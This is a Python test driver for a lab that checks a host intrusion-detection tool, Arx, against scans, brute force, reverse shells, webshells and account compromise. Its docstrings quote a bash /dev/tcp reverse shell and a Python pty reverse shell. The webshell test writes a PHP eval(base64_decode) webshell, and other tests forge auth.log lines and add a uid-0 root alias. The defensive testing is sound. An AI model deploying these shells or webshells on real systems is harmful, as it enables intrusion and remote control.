#!/usr/bin/env python3
"""Driver del mini-lab Arx — corre DENTRO del contenedor víctima.

Modos (los orquesta lab/docker-lab.sh con un contenedor atacante separado):
  prep              learn ×2 + seal + canario + listeners señuelo 9001-9012
  net-scan <ip>     L1: verifica detección del escaneo y bloqueo nft de la IP
  release           libera los bloqueos Tier 1 (entre fases de red)
  net-brute <ip>    L2: verifica detección de fuerza bruta y bloqueo nft
  net-revsh <ip>    L6: detección + canal bloqueado + SOLO el dueño suspendido
  net-revsh-verify <ip>  L6: el canal sigue muerto sin suspensión y la reversión lo revive
  net-tarpit <ip>   Tarpit (Core): estrangula la IP del escaneo en vez de bloquearla
  sandbox           F6 estático: distingue un fichero malicioso de uno benigno (sin ejecutar)
  forensics         F16: informe forense sellado de los incidentes + detección de manipulación
  hostile           ficheros-trampa contra el bucle de guardia: no debe colgarse ni morir
  identity          bloqueo de cuenta real: sesiones cerradas, llave fuera, solo `unlock` la abre
  identity-llm <ip> veredicto del modelo sobre un acceso real sin terminal desde el atacante
  operator <ip> <si|no|no-sesion>  ¿esa IP se considera un operador intocable?
  identity-forged   una línea falsa en auth.log no debe bloquear a nadie
  identity-unlock   levanta el bloqueo de bob (lo decide una persona)
  uid0              alias de root: alerta crítica; bloquearlo no afecta a root
  proposal-apply    aplica el cierre de contraseñas de SSH propuesto por Arx
  proposal-revert   lo deshace
  vaccine-sign      firma un paquete de prueba, otro alterado y otro de otra clave
  vaccine-apply <pub> <valid|insufficient>  validación en ESTE host, descargando de otra máquina
  vaccine-intel     una IP de vacuna conectada: se detecta y se bloquea
  forward-up        un "contenedor" con un servicio publicado por DNAT
  forward-block <ip> bloquea esa IP; el efecto se mide desde el atacante
  levels            L4, L5, L7, L8, L9 en la víctima + scoreboard
  all               prep + levels (modo clásico de contenedor único)

Cada modo imprime [PASS]/[FAIL] por nivel y sale != 0 si falla.
"""
import json
import os
import signal
import socket
import subprocess
import sys
import time

sys.path.insert(0, "/src/src")
os.environ["PYTHONPATH"] = "/src/src"  # los subprocesos `arx ...` heredan esto
os.environ.setdefault("ARX_CONFIG_DIR", "/work/labcfg")
os.environ.setdefault("ARX_STATE_DIR", "/work/labstate")

from arx import config  # noqa: E402

score = []


def report(level, ok, evidence):
    score.append(ok)
    print(f"[{'PASS' if ok else 'FAIL'}] nivel {level}: {evidence}")
    if not ok:  # un FAIL debe explicarse solo: así se distinguió B9 de un problema de reloj
        print(f"  acciones Tier 1 en la última hora: "
              f"{len(config.read_json(config.state_dir() / 'tier1_actions.json', []))}")
        for i in incidents()[-6:]:
            print(f"  · {(i.get('detail') or '')[:70]} => {(i.get('status') or '')[:70]}")


def sh(cmd, **kw):
    return subprocess.run(cmd, shell=isinstance(cmd, str),
                          capture_output=True, text=True, **kw)


def arx(*args):
    r = sh([sys.executable, "-m", "arx.cli", *args])
    return (r.stdout or "") + (r.stderr or "")


def incidents():
    try:
        lines = (config.state_dir() / "incidents.jsonl").read_text().splitlines()
    except OSError:
        return []
    out = []
    for line in lines:
        try:
            out.append(json.loads(line))
        except ValueError:
            pass
    return out


def sweep():
    return arx("guard", "--once", "--enforce")


def _nft_set(name):
    return sh(["nft", "list", "set", "inet", "arx", name]).stdout


def prep():
    config.write_json(config.config_dir() / "config.json",
                      {"llm_daily_budget": 0, "lab": True})
    print("── preparación: verificar listeners 9001-9012 + learn ×2 + seal + canario ──")
    # Los listeners se siembran en el entrypoint del contenedor (docker exec mata el
    # árbol de procesos al salir — B7). Aquí se VERIFICA, con honestidad si faltan.
    dead = [p for p in range(9001, 9013)
            if socket.socket(socket.AF_INET, socket.SOCK_STREAM).connect_ex(("127.0.0.1", p)) != 0]
    if dead:
        print(f"listeners señuelo caídos: {dead} — deben nacer en el entrypoint")
        return 1
    # 0.1.2 (03-H9): solo la sesión de una cuenta que ADMINISTRA protege su IP; la cuenta de administración del lab
    # (grupo sudo) existe antes del sellado, como la de cualquier servidor
    sh("id ana >/dev/null 2>&1 || useradd -m -s /bin/bash -G sudo ana; echo ana:clave-ana | chpasswd")
    arx("learn")
    arx("learn")
    out = arx("learn", "--seal")
    assert "sellad" in out.lower() or "seal" in out.lower(), f"seal falló: {out}"
    print(arx("canaries", "plant").strip()[:120])
    return 0


def net_scan(ip):
    sweep()
    found = any("scan from" in i.get("detail", "") and ip in i.get("detail", "")
                for i in incidents())
    # 0.1.2 (03-H2): un escaneo son SYN que cualquiera falsifica: va a su set (corta sus conexiones NUEVAS), nunca al
    # bloqueo pleno de block_ipv4 (que tiraría también las respuestas a lo que inicia este servidor)
    blocked = ip in _nft_set("scan_block4") and ip not in _nft_set("block_ipv4")
    ok = found and blocked
    print(f"[{'PASS' if ok else 'FAIL'}] nivel 1: escaneo detectado={found} · "
          f"IP en scan_block4 (solo conexiones nuevas)={blocked}")
    return 0 if ok else 1


def release():
    """Libera los bloqueos Tier 1 activos entre fases: los de plazo, como si hubieran expirado; los indefinidos (rc7:
    el C2 y el origen de una intrusión esperan a que alguien decida), levantados como lo haría una persona."""
    from datetime import datetime, timedelta, timezone
    from arx.modules import response
    # más allá del techo de la reincidencia (rc8: quien vuelve se bloquea 6 h, 24 h, 7 días)
    later = datetime.now(timezone.utc) + timedelta(days=8)
    n = len(response.expire_blocks(now=later))
    for fp in {str(b.get("fp") or "") for b in response._load_blocks() if b.get("decision") in response.BLOCK_DECISIONS}:
        if fp and response.lift_blocks(fp, "lab")[0]:
            n += 1
    print(f"── bloqueos Tier 1 liberados entre fases: {n} ──")
    return 0


def net_brute(ip):
    sweep()
    found = any("authentication failures from" in i.get("detail", "")
                and ip in i.get("detail", "") for i in incidents())
    blocked = ip in _nft_set("block_ipv4")
    ok = found and blocked
    print(f"[{'PASS' if ok else 'FAIL'}] nivel 2: fuerza bruta detectada={found} · "
          f"IP en block_ipv4={blocked}")
    return 0 if ok else 1


C2_PORT = 4444


def _c2_conns(ip, port=C2_PORT):
    from arx.modules import recon
    return [c for c in recon.connection_owners()
            if c.get("remote_ip") == ip and c.get("remote_port") == port
            and c.get("state") == "ESTABLISHED"]


def _proc_state(pid):
    return sh(["ps", "-o", "stat=", "-p", str(pid)]).stdout.strip()


def _wait_file(path, seconds):
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        if os.path.exists(path):
            return True
        time.sleep(0.25)
    return os.path.exists(path)


def net_revsh(ip):
    """L6, fase 1: `bash -i >& /dev/tcp/<atacante>/4444` lanzado por docker-lab.sh.

    Pasa si la orden previa del atacante se ejecutó (el shell es real), Arx lo detecta,
    el canal queda en c2_out4, el dueño queda suspendido y otro bash del host NO (B9).
    """
    owner = None
    for _ in range(40):  # esperar a que el socket C2 se establezca (≤10 s)
        owner = next((c["pid"] for c in _c2_conns(ip) if c.get("pid")), None)
        if owner:
            break
        time.sleep(0.25)
    if not owner:
        report(6, False, "el reverse shell no llegó a establecer el canal C2")
        return 1
    executed = _wait_file("/tmp/c2-antes", 5)
    bystander = subprocess.Popen(["bash", "-c", "while :; do sleep 1; done"])
    time.sleep(0.5)
    sweep()
    # el incidente se registra con kind="incident"; el tipo del hallazgo va en el detalle
    detected = any("outbound connection" in i.get("detail", "") and ip in i.get("detail", "")
                   for i in incidents())
    blocked = f"{ip} . {C2_PORT}" in _nft_set("c2_out4")
    suspended = _proc_state(owner).startswith("T")
    bystander_ok = not _proc_state(bystander.pid).startswith("T")
    bystander.kill()
    report(6, executed and detected and blocked and suspended and bystander_ok,
           f"orden previa ejecutada={executed} · detectado={detected} · "
           f"canal bloqueado={blocked} · dueño suspendido={suspended} · "
           f"otro bash intacto={bystander_ok}")
    return 0 if all(score) else 1


def net_revsh_py(ip, port=4445):
    """L6b (W3, 0.1.0): `python3 -c '… os.dup2(s.fileno(), 0/1/2); pty.spawn("/bin/sh")'` lanzado por docker-lab.sh.

    Python no está en la lista de shells por nombre: pasa solo si Arx la reconoce por su comportamiento (su entrada y
    salida son el socket saliente), corta el canal y suspende al dueño, y no a otro python del host."""
    owner = None
    for _ in range(40):
        owner = next((c["pid"] for c in _c2_conns(ip, port) if c.get("pid")), None)
        if owner:
            break
        time.sleep(0.25)
    if not owner:
        report(6, False, "la reverse shell en Python no llegó a establecer el canal C2")
        return 1
    executed = _wait_file("/tmp/c2py-antes", 5)
    bystander = subprocess.Popen(["python3", "-c", "import time\nwhile True: time.sleep(1)"])
    time.sleep(0.5)
    sweep()
    detected = any("input and output on an outbound connection" in i.get("detail", "") and ip in i.get("detail", "")
                   for i in incidents())
    blocked = f"{ip} . {port}" in _nft_set("c2_out4")
    suspended = _proc_state(owner).startswith("T")
    bystander_ok = not _proc_state(bystander.pid).startswith("T")
    bystander.kill()
    report(6, executed and detected and blocked and suspended and bystander_ok,
           f"python: orden previa ejecutada={executed} · detectada por comportamiento={detected} · "
           f"canal bloqueado={blocked} · dueño suspendido={suspended} · otro python intacto={bystander_ok}")
    return 0 if all(score) else 1


def net_revsh_verify(ip):
    """L6, fase 2: el corte es real por sí solo y la reversión lo deshace de verdad.

    Se descongela el shell para probar el canal sin la ayuda de la suspensión: la orden
    enviada tras el bloqueo no debe llegar ni debe poder reconectar. El corte no caduca (rc7:
    espera tu decisión); al levantarlo una persona, la orden retenida debe llegar por
    retransmisión TCP: esa es la prueba de que es reversible.
    """
    from arx.modules import response
    pids = [c["pid"] for c in _c2_conns(ip) if c.get("pid")]
    for pid in pids:
        os.kill(pid, signal.SIGCONT)
    time.sleep(4)
    leaked = os.path.exists("/tmp/c2-despues")
    reconnect = sh(["timeout", "3", "bash", "-c",
                    f"exec 3<>/dev/tcp/{ip}/{C2_PORT}"]).returncode == 0
    pending = bool(response._decidable_matches(
        f"{ip}:{C2_PORT}", [b for b in response._load_blocks() if b.get("decision") == "pending"]))
    from datetime import datetime, timedelta, timezone
    response.expire_blocks(now=datetime.now(timezone.utc) + timedelta(days=30))   # un mes después: sigue
    still = f"{ip} . {C2_PORT}" in _nft_set("c2_out4")
    lifted = response.lift_blocks(f"{ip}:{C2_PORT}", "lab")[0]
    unblocked = still and lifted and f"{ip} . {C2_PORT}" not in _nft_set("c2_out4")
    resumed = _wait_file("/tmp/c2-despues", 30)
    for pid in pids:  # limpieza: el shell del lab no debe seguir vivo en los niveles siguientes
        try:
            os.kill(pid, signal.SIGKILL)
        except OSError:
            pass
    report(6, bool(pids) and not leaked and not reconnect and pending and unblocked and resumed,
           f"orden durante el bloqueo llegó={leaked} · reconexión posible={reconnect} · "
           f"espera tu decisión={pending} · sigue al mes y se levanta al decidirlo={unblocked} · "
           f"orden retenida llegó tras levantarlo={resumed}")
    return 0 if all(score) else 1


def _set_config(key, value):
    """Una clave, como la deja una orden oficial: sobre lo que hay en el disco."""
    from arx.modules import config_cli
    done, why = config_cli.official_save({**(config.load_config_disk() or {}), key: value}, key, asked=True)
    if not done:
        raise SystemExit(f"{key} {value}: {why}")


def net_tarpit(ip):
    """Tarpit (Core): con política ip_response='tarpit', un escaneo no se bloquea entero. Desde 0.1.2 (lim-red, L2-9)
    va al set de escaneo, que corta lo nuevo hacia los puertos NO públicos y deja pasar lo de los públicos (un SYN se
    falsifica: un visitante real con esa IP sigue entrando en la web). Pizarra limpia: es un PRIMER contacto, no una
    reaparición tras bloqueo. Reutiliza el escaneo real del L1.
    """
    _slate(keep_scan=True)  # la pista la acaba de llenar el escaneo: es lo que se va a medir
    # el sshd de la víctima, puerto público declarado: el freno lo deja pasar (el control de docker-lab.sh). Sin
    # declararlo, un puerto solo es público tras recibir conexiones de varias redes de Internet, y aquí no las hay
    _set_config("public_ports", [22])
    _set_config("ip_response", "tarpit")   # política Core: estrangular, no bloquear
    sweep()
    tarpitted = ip in _nft_set("scan_block4")
    not_blocked = ip not in _nft_set("block_ipv4")
    throttled = "@pub_ports" in sh(["nft", "list", "chain", "inet", "arx", "input"]).stdout
    public = "22" in _nft_set("pub_ports").partition("elements")[2]
    ok = tarpitted and not_blocked and throttled and public
    print(f"[{'PASS' if ok else 'FAIL'}] tarpit (Core): en el set de escaneo={tarpitted} · "
          f"NO bloqueada={not_blocked} · reglas con paso a lo público activas={throttled} · "
          f"el 22 es público={public}")
    _set_config("ip_response", "block")    # restaurar el modo por defecto
    return 0 if ok else 1  # docker-lab.sh mide el efecto desde el atacante y luego libera


def _slate(keep_scan=False):
    """Pizarra limpia entre escenarios independientes: el freno no debe mezclarlos."""
    from arx.modules import response
    for path in (response._findings_path(), response._blocks_path(), response._actions_path(),
                 response._llm_locks_path()):
        config.write_json(path, {} if "findings" in path.name else [])
    # el estado y el kernel van juntos: si no, una IP sigue bloqueada sin que Arx lo sepa
    for name in ("block_ipv4", "scan_block4", "tarpit4", "c2_out4") + (() if keep_scan else ("scan4",)):
        sh(["nft", "flush", "set", "inet", "arx", name])


def hostile():
    """El bucle de guardia lee datos que controla el atacante. Cada trampa colgaba o tumbaba
    a Arx: el barrido debe terminar y el dropper real quedar suspendido."""
    tail = b"nc -" + b"e" * (3 * 1024 * 1024)
    ok_all = True

    def trap(name, path, prepare=None, after=None):
        nonlocal ok_all
        _slate()
        sh(["cp", "/usr/bin/yes", path])
        if prepare:
            prepare(path)
        proc = subprocess.Popen([path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(0.5)
        if after:
            after(path)
        try:
            r = sh([sys.executable, "-m", "arx.cli", "guard", "--once", "--enforce"], timeout=45)
            finished, rc = True, r.returncode
        except subprocess.TimeoutExpired:
            finished, rc = False, None
        state = _proc_state(proc.pid)
        ok = finished and rc == 0 and state.startswith("T")
        ok_all = ok_all and ok
        print(f"[{'PASS' if ok else 'FAIL'}] trampa {name}: barrido terminó={finished} · rc={rc} · "
              f"dropper en estado {state}")
        proc.kill()

    trap("regex (cola de 3 MiB)", "/tmp/t-regex", lambda p: open(p, "ab").write(tail))
    trap("FIFO en la ruta", "/tmp/t-fifo",
         after=lambda p: (os.unlink(p), os.mkfifo(p)))
    trap("se borra a sí mismo", "/tmp/t-borra", after=os.unlink)
    trap("nombre no UTF-8", os.fsdecode(b"/tmp/t-\xff\xfe"))
    trap("salto de línea en el nombre", "/tmp/t-\n  [info] todo en orden")
    _slate()
    return 0 if ok_all else 1


def _alive_of(user):
    """Procesos vivos de una cuenta. En el contenedor nadie recoge a los zombis: no cuentan."""
    rows = sh(["ps", "-u", user, "-o", "pid=,stat="]).stdout.splitlines()
    return [r.split()[0] for r in rows if not r.split()[1].startswith("Z")]


def identity():
    """Bloqueo de cuenta REAL con sshd: lo que importa es si el acceso entra o no, si lo que
    dejó corriendo muere y si el reloj la desbloquea (no debe)."""
    import pwd
    from datetime import datetime, timedelta, timezone
    from arx.modules import response
    _slate()
    sh("id bob >/dev/null 2>&1 || useradd -m -s /bin/bash bob; "
       "ssh-keygen -q -t ed25519 -N '' -f /tmp/bobkey -C lab <<<y >/dev/null 2>&1; "
       "mkdir -p /home/bob/.ssh; cp /tmp/bobkey.pub /home/bob/.ssh/authorized_keys; "
       "chown -R bob: /home/bob/.ssh; chmod 700 /home/bob/.ssh; echo bob:clave-bob | chpasswd",
       executable="/bin/bash")
    ssh = ["ssh", "-i", "/tmp/bobkey", "-o", "StrictHostKeyChecking=no", "-o", "BatchMode=yes",
           "-o", "ConnectTimeout=5", "bob@127.0.0.1"]

    def key_enters():
        return sh([*ssh, "true"]).returncode == 0
    before = key_enters()
    # lo que un intruso dejaría: sesión sin terminal, con terminal, un proceso desligado y un
    # proceso de root nacido de su sesión (lo que deja un `sudo -i`: uid 0, loginuid suyo)
    plain = subprocess.Popen([*ssh, "sleep 600"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    tty = subprocess.Popen([*ssh[:-1], "-tt", "bob@127.0.0.1", "sleep 600"], stdin=subprocess.PIPE,
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    sh([*ssh, "nohup sleep 900 >/dev/null 2>&1 &"])
    uid = pwd.getpwnam("bob").pw_uid
    root_child = subprocess.Popen(["sh", "-c", f"echo {uid} > /proc/self/loginuid; exec sleep 900"])
    time.sleep(1.5)
    bob_procs = _alive_of("bob")
    rep = response.contain_identity(
        {"kind": "login_users", "sev": "high", "detail": "nuevo en login_users: bob@127.0.0.1",
         "set": "login_users", "item": "bob@127.0.0.1", "target": {"user": "bob@127.0.0.1"}}, "lab")
    locked = rep["locked"] and not key_enters()
    try:
        plain.wait(10), tty.wait(10), root_child.wait(10)
    except subprocess.TimeoutExpired:
        pass
    sessions_dead = plain.poll() is not None and tty.poll() is not None
    root_dead = root_child.poll() is not None
    left = _alive_of("bob")
    print(f"  procesos de bob antes: {len(bob_procs)} · cerrados según Arx: {len(rep['closed'])} · "
          f"después: {len(left)}")
    # el reloj nunca desbloquea
    later = datetime.now(timezone.utc) + timedelta(days=30)
    response.expire_blocks(now=later)
    still_locked = not key_enters()
    in_list = [a["user"] for a in response.locked_accounts()] == ["bob"]
    done = response.unlock_account("bob")
    restored = key_enters()
    # una cuenta que el admin ya tenía bloqueada debe seguir bloqueada al desbloquear
    sh("id carol >/dev/null 2>&1 || useradd -m carol; echo carol:x | chpasswd; usermod -L carol")
    response._lock_account("carol", {"kind": "login_users", "detail": "lab carol"})
    response.unlock_account("carol")
    admin_lock = sh(["passwd", "-S", "carol"]).stdout.split()[1] == "L"
    ok = (before and bob_procs and locked and sessions_dead and root_dead and not left and still_locked
          and in_list and restored and admin_lock)
    print(f"[{'PASS' if ok else 'FAIL'}] identidad: llave entra antes={before} · bloqueada de verdad={locked} · "
          f"sesiones cerradas={sessions_dead} · nada de bob vivo={not left} · root de su sesión cerrado={root_dead} · "
          f"sigue bloqueada al mes={still_locked} · unlock={restored} ({done}) · "
          f"bloqueo previo del admin respetado={admin_lock}")
    _slate()
    return 0 if ok else 1


def _lab_answer(fp, verdict="threat", confidence=92):
    return ("Unknown access in a live session.\nVERDICTS: "
            + json.dumps([{"id": fp, "verdict": verdict, "confidence": confidence, "reason": "lab"}]))


def _lab_model(guard, fp, verdict="threat", confidence=92):
    """El modelo del lab, por los dos canales de producción (B79): el análisis para personas y el veredicto por su
    canal estructurado, validado con el mismo `checked_verdicts`. La línea VERDICTS del análisis se ignora a propósito;
    sin esto, el lab no entregaba ningún veredicto y nada actuaba."""
    guard._assess_with_engine = lambda new, b, c: _lab_answer(fp, verdict, confidence)
    obj = {"verdicts": [{"id": fp, "verdict": verdict, "confidence": confidence, "reason": "lab"}]}
    guard._verdicts_with_engine = lambda new, b, c: guard.checked_verdicts(obj, {fp})


def identity_story(ip):
    """P0-4 (plan definitivo de 0.1.0): una cuenta se cierra por lo que hace tras entrar, no por el acceso solo ni por
    un modelo. bob entra con su contraseña robada, planta en su ~/.bashrc una línea que baja y ejecuta código y lanza
    un programa oculto desde /var/tmp: la historia la contienen las reglas, sin clave de IA."""
    from arx.modules import baseline, guard, intrusion
    _slate()
    base = baseline.load()
    cfg = {"lab": True}
    for attempt in range(6):   # el .bashrc y el programa llegan con la sesión: a veces en el barrido siguiente
        findings, _outcomes = guard.sweep(base, enforce=True, include_suid=False, cfg=cfg)
        reps = intrusion.step(findings, cfg, True)
        if reps:
            break
        time.sleep(3)
    rep = next((r for r in reps if r.get("user") == "bob"), {}) if reps else {}
    print("  " + (rep.get("summary") or "(no story contained)").replace("\n", "\n  "))
    locked = sh(["passwd", "-S", "bob"]).stdout.split()[1] == "L"
    ip_blocked = ip in _nft_set("block_ipv4")
    ok = bool(rep.get("locked")) and locked and ip_blocked and not _alive_of("bob")
    print(f"[{'PASS' if ok else 'FAIL'}] identidad por su historia: cuenta bloqueada={locked} · nada de bob vivo · "
          f"IP de origen bloqueada={ip_blocked}")
    # la llave que el escenario «identidad» le puso a bob tras el sellado es, en esta historia, persistencia del
    # intruso: la contención la retira (bien hecho). El lab la repone, como haría su dueño, para lo que sigue
    if os.path.exists("/tmp/bobkey.pub"):
        sh("mkdir -p /home/bob/.ssh; cp /tmp/bobkey.pub /home/bob/.ssh/authorized_keys; "
           "chown -R bob: /home/bob/.ssh; chmod 700 /home/bob/.ssh; chmod 600 /home/bob/.ssh/authorized_keys")
    return 0 if ok else 1


def identity_llm(ip):
    """Veredicto del modelo de punta a punta. El modelo se sustituye por su respuesta: lo que se
    prueba es qué hace Arx con ella. El acceso (sin terminal) y la línea falsa son reales."""
    from arx.modules import baseline, guard
    _slate()
    base = baseline.load()
    cfg = {"lab": True}
    findings, outcomes = guard.sweep(base, enforce=True, include_suid=False, cfg=cfg)
    pairs = list(zip(findings, outcomes))
    real = next((p for p in pairs if p[0].get("item") == f"bob@{ip}"), None)
    if real is None:
        print(f"[FAIL] identidad+modelo: un acceso sin terminal de bob@{ip} no se detectó")
        return 1
    print(f"  hechos que recibe el modelo: {guard.build_dossier([real], base)['new_findings'][0]['facts']}")
    _lab_model(guard, real[1]["fp"])
    slow = guard.SlowLayer(cfg, base, enforce=True)
    slow.feed([real[0]], [real[1]])
    rep = slow.reports[0] if slow.reports else {}
    print("  " + (rep.get("summary") or "").replace("\n", "\n  "))
    locked = sh(["passwd", "-S", "bob"]).stdout.split()[1] == "L"
    ip_blocked = ip in _nft_set("block_ipv4")
    ok = bool(rep.get("locked")) and locked and ip_blocked and not _alive_of("bob")
    print(f"[{'PASS' if ok else 'FAIL'}] identidad+modelo: cuenta bloqueada={locked} · nada de bob vivo · "
          f"IP de origen bloqueada={ip_blocked}")
    return 0 if ok else 1


def operator(ip, expected):
    """¿Esta IP se considera un operador intocable? Se decide varias veces, separadas como las decisiones de verdad: la
    protección pide persistir, y si la cuenta administra se pregunta en segundo plano (la ruta caliente no espera)."""
    from arx.modules import response
    config.write_json(config.state_dir() / "ssh-peers.json", {})
    seen = []
    for _ in range(4):
        seen.append(ip in response._never_block_ips())
        time.sleep(1.5)
    ok = seen[-1] == (expected == "si")
    what = {"si": "la sesión de una cuenta que administra sí protege",
            "no-sesion": "la sesión de una cuenta que no administra no protege (03-H9)"}.get(
        expected, "una conexión sin autenticar no protege")
    print(f"[{'PASS' if ok else 'FAIL'}] {what}: intocable={seen[-1]}")
    return 0 if ok else 1


def identity_forged():
    """Un usuario sin privilegios escribe en auth.log: el veredicto no debe tocar a la víctima."""
    from arx.modules import baseline, guard
    _slate()
    base = baseline.load()
    sh("id dana >/dev/null 2>&1 || useradd -m dana; echo dana:x | chpasswd")
    guard.sweep(base, enforce=True, include_suid=False, cfg={})  # pone al día el cursor de auth.log
    sh(["su", "nobody", "-s", "/bin/sh", "-c",
        "logger -p auth.info -t 'sshd[1]' 'Accepted password for dana from 198.51.100.7 port 1 ssh2'"])
    time.sleep(1)
    findings, outcomes = guard.sweep(base, enforce=True, include_suid=False, cfg={})
    forged = next((p for p in zip(findings, outcomes) if p[0].get("item") == "dana@198.51.100.7"), None)
    if forged is None:
        print("[FAIL] línea falsa: logger no llegó a auth.log; la prueba no prueba nada")
        return 1
    # P0-4: ni el modelo (que ya no cierra cuentas por un acceso) ni la historia (un acceso solo no es una intrusión)
    from arx.modules import intrusion
    _lab_model(guard, forged[1]["fp"])
    slow = guard.SlowLayer({}, base, enforce=True)
    slow.feed([forged[0]], [forged[1]])
    reps = intrusion.step(findings, {}, True)
    untouched = sh(["passwd", "-S", "dana"]).stdout.split()[1] == "P"
    no_story = not any(r.get("user") == "dana" for r in reps)
    ok = untouched and no_story and not slow.reports
    print(f"[{'PASS' if ok else 'FAIL'}] línea falsificada con logger: dana intacta={untouched} · "
          f"sin historia contenida={no_story}")
    return 0 if ok else 1


def identity_unlock():
    from arx.modules import response
    done = response.unlock_account("bob")
    print(f"── bob desbloqueado: {done} ──")
    return 0 if done and not response.revert_failed(done) else 1


def uid0():
    """Un alias de root: alerta crítica, y bloquearlo no debe afectar a root."""
    from arx.modules import baseline, guard, response
    _slate()
    sh("useradd -o -u 0 -M -s /bin/bash toor; echo toor:x | chpasswd")
    base = baseline.load()
    findings, outcomes = guard.sweep(base, enforce=True, include_suid=False, cfg={})
    pair = next((p for p in zip(findings, outcomes) if p[0].get("kind") == "uid0_account"), None)
    if pair is None:
        print("[FAIL] alias de root: no se detectó")
        sh("sed -i '/^toor:/d' /etc/passwd /etc/shadow")
        return 1
    crit, tier2 = pair[0]["sev"] == "crit", pair[1]["tier"] == 2
    item = response.authorize_pending(pair[1]["pending_id"])
    from arx.modules.response import accounts_lock
    for o in accounts_lock._LOCKOUT.get("toor") or []:   # con quién se cuenta para entrar si se bloquea
        print(f"    {o['user']}: {o['state']} · administra: {o['admin'].get('state')} {o['admin'].get('why') or ''} · "
              + " · ".join(f"{w['via']} {w['state']} {w.get('why') or ''}".strip() for w in o["ways"]))
    alias_locked = sh(["passwd", "-S", "toor"]).stdout.split()[1] == "L"
    root_ok = sh(["passwd", "-S", "root"]).stdout.split()[1] == "P"
    arx_alive = os.getuid() == 0 and sh(["id", "-u"]).stdout.strip() == "0"
    ok = crit and tier2 and alias_locked and root_ok and arx_alive
    print(f"[{'PASS' if ok else 'FAIL'}] alias de root: crítico={crit} · espera al humano={tier2} · "
          f"alias bloqueado={alias_locked} · root intacto={root_ok} · {item['executed'][:60]}…")
    sh("sed -i '/^toor:/d' /etc/passwd /etc/shadow")
    _slate()
    return 0 if ok else 1


def webshell():
    """W3 (0.1.0): el servidor web (www-data) escribe un .php con firma de webshell en su raíz: crítico y a la
    cuarentena; el mismo script desplegado por root no se mira; y `arx restore` lo devuelve."""
    from arx.modules import guard, response, baseline
    _slate()
    sh("mkdir -p /var/www/html/wp-content/uploads && chown -R www-data: /var/www/html")
    base = baseline.load()
    guard.sweep(base, enforce=True, include_suid=False, cfg={})  # primer recorrido de la raíz: siembra
    sh("echo '<?php echo 1;' > /var/www/html/deploy.php")       # lo despliega root: no se mira
    sh(["su", "-s", "/bin/sh", "www-data", "-c",
        "printf '<?php @eval(base64_decode($_POST[\"x\"])); ?>' > /var/www/html/wp-content/uploads/404.php"])
    findings, outcomes = guard.sweep(base, enforce=True, include_suid=False, cfg={})
    hits = [(f, o) for f, o in zip(findings, outcomes) if f.get("kind") == "webshell_file"]
    paths = [f["target"]["path"] for f, _ in hits]
    crit = [f["sev"] for f, _ in hits] == ["crit"]
    moved = not os.path.exists("/var/www/html/wp-content/uploads/404.php")
    deploy_ignored = "/var/www/html/deploy.php" not in paths
    q = next((x for x in response.list_quarantine() if x["origin"].endswith("/404.php")), None)
    back = bool(q) and str(response.restore_quarantined(q["id"])).startswith(("restored", "restaurado"))
    ok = crit and moved and deploy_ignored and back
    print(f"[{'PASS' if ok else 'FAIL'}] webshell en la raíz web: crítico={crit} · a la cuarentena={moved} · "
          f"despliegue de root ignorado={deploy_ignored} · restore lo devuelve={back} · "
          f"{(hits[0][1].get('status') or '')[:70] if hits else 'sin hallazgo'}")
    sh("rm -rf /var/www/html")
    _slate()
    return 0 if ok else 1


def forward_up():
    """Un "contenedor": otra red con un servicio publicado por DNAT, como hace Docker."""
    sh("""ip netns add c1
ip link add veth0 type veth peer name veth1
ip link set veth1 netns c1
ip addr add 10.99.0.1/24 dev veth0
ip link set veth0 up
ip netns exec c1 ip addr add 10.99.0.2/24 dev veth1
ip netns exec c1 ip link set veth1 up
ip netns exec c1 ip link set lo up
ip netns exec c1 ip route add default via 10.99.0.1
sysctl -q net.ipv4.ip_forward=1
nft add table ip natlab
nft 'add chain ip natlab pre { type nat hook prerouting priority -100; }'
nft add rule ip natlab pre tcp dport 8088 dnat to 10.99.0.2:8088
nohup ip netns exec c1 nc -k -l 8088 >/dev/null 2>&1 &
""")
    time.sleep(1)
    return 0


def forward_block(ip):
    from arx.modules import response
    _slate()
    status, revert = response._execute_tier1(
        {"kind": "auth_bruteforce", "sev": "high", "detail": f"lab forward {ip}", "target": {"ip": ip}}, {})
    print(f"  {status}")
    print("  " + sh(["nft", "list", "chain", "inet", "arx", "forward"]).stdout.replace("\n", "\n  "))
    return 0 if revert else 1


def proposal_apply():
    from arx.modules import proposals
    _slate()
    sh("mkdir -p /root/.ssh; cat /tmp/bobkey.pub >> /root/.ssh/authorized_keys; chmod 700 /root/.ssh")
    sh("grep -q sshd_config.d /etc/ssh/sshd_config || sed -i '1i Include /etc/ssh/sshd_config.d/*.conf' /etc/ssh/sshd_config")
    sh("sed -i 's/^#\\?PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config; pkill -HUP -x sshd || true")
    offered = [p["id"] for p in proposals.all_proposals()]
    msg = proposals.apply_ssh("ssh-no-password")
    time.sleep(1)
    key = sh(["ssh", "-i", "/tmp/bobkey", "-o", "StrictHostKeyChecking=no", "-o", "BatchMode=yes",
              "-o", "ConnectTimeout=5", "bob@127.0.0.1", "true"]).returncode == 0
    ok = "ssh-no-password" in offered and msg.startswith("done") and key
    print(f"[{'PASS' if ok else 'FAIL'}] propuesta: ofrecida={'ssh-no-password' in offered} · {msg[:60]}… · la llave sigue entrando={key}")
    return 0 if ok else 1


def proposal_revert():
    from arx.modules import proposals
    msg = proposals.revert_ssh("ssh-no-password")
    time.sleep(1)
    print(f"── {msg} ──")
    return 0 if msg.startswith("undone") else 1


def _lab_feed(serial=1, revoked=()):
    return {"serial": serial, "issued": "2026-11-05T00:00:00+00:00", "revoked": list(revoked), "vaccines": [
        {"id": "lab-ip", "version": 1, "description": "IP de prueba del lab", "iocs": {"ips": ["185.220.101.50"]}},
        {"id": "lab-regla", "version": 1, "description": "minero de prueba", "iocs": {},
         "rules": [{"id": "minero", "verdict": "malicious", "regex": "lab-minero-[a-z]{1,8}",
                    "must_match": ["corre lab-minero-abc"], "must_not_match": ["un texto normal"]}]},
        {"id": "lab-hostil-red", "version": 1, "description": "bloquea todo", "iocs": {"ips": ["10.0.0.0/8"]}},
        {"id": "lab-hostil-regex", "version": 1, "description": "cuelga el bucle", "iocs": {},
